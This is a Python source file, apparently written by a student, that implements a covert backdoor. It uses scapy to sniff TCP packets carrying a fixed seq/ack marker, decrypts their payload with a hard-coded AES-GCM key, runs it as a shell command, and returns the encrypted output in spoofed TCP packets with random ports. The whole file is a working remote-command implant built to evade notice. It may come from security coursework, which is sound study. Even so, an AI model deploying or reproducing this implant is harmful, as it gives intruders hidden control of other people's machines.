# Evelyn Gerber <rgg5169@rit.edu>

from scapy.all import *
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

SECRET_KEY = b'38bbbb78a3c265fb8e1215bebeff1121'
aesgcm = AESGCM(SECRET_KEY)
NONCE_SIZE = 12

# Gets list of interfaces with active ip
def get_active_interfaces():
    active_interfaces = []

    for iface in get_if_list():
        ip = get_if_addr(iface)
        if ip and ip != '0.0.0.0':
            active_interfaces.append(iface)

    return active_interfaces

# Encrypts message
def encrypt_message(message):
    nonce = os.urandom(NONCE_SIZE)
    encrypted = aesgcm.encrypt(nonce, message.encode(), None)
    return nonce + encrypted

# Decrypts message
# this is AES GCM so it's authenticated as well
def decrypt_message(encrypted_data):
    if len(encrypted_data) < NONCE_SIZE:
        raise ValueError("Message too short")

    nonce = encrypted_data[:NONCE_SIZE]
    ciphertext = encrypted_data[NONCE_SIZE:]

    try:
        decrypted = aesgcm.decrypt(nonce, ciphertext, None)
        return decrypted.decode()
    except:
        raise ValueError("Authentication failed")

def packet_handler(packet, ips):
    # Fixed ack and seq just reduce packets we have to process
    if IP in packet and packet[IP].dst in ips and TCP in packet and packet[TCP].seq == 67 and packet[TCP].ack == 67 and Raw in packet:
        try:
            msg = decrypt_message(packet[Raw].load) # Decrypt message from sender

            ip = IP(dst=packet[IP].src, src=packet[IP].dst) # Flip ip addresses - src becomes dst...
            tcp = TCP(dport=random.randint(1, 2**16-1), sport=random.randint(1, 2**16-1), seq=67, ack=67) # Ports don't matter - set them to whatever

            result = subprocess.run(msg, shell=True, capture_output=True, text=True) # Run command in /bin/sh

            response = ip/tcp/encrypt_message(result.stdout + result.stderr) # Concat stdout and stderr and encrypt it 

            send(response, verbose=0)
        except:
            pass

# Gather list of ips to make sure we only listen for packets that are ours
ips = []
for iface in get_if_list():
    ip = get_if_addr(iface)
    if ip != '0.0.0.0':
        ips.append(ip)

# Listen on all interfaces for tcp packets
sniff(filter="tcp", prn=lambda packet: packet_handler(packet, ips), store=0, iface=get_active_interfaces())
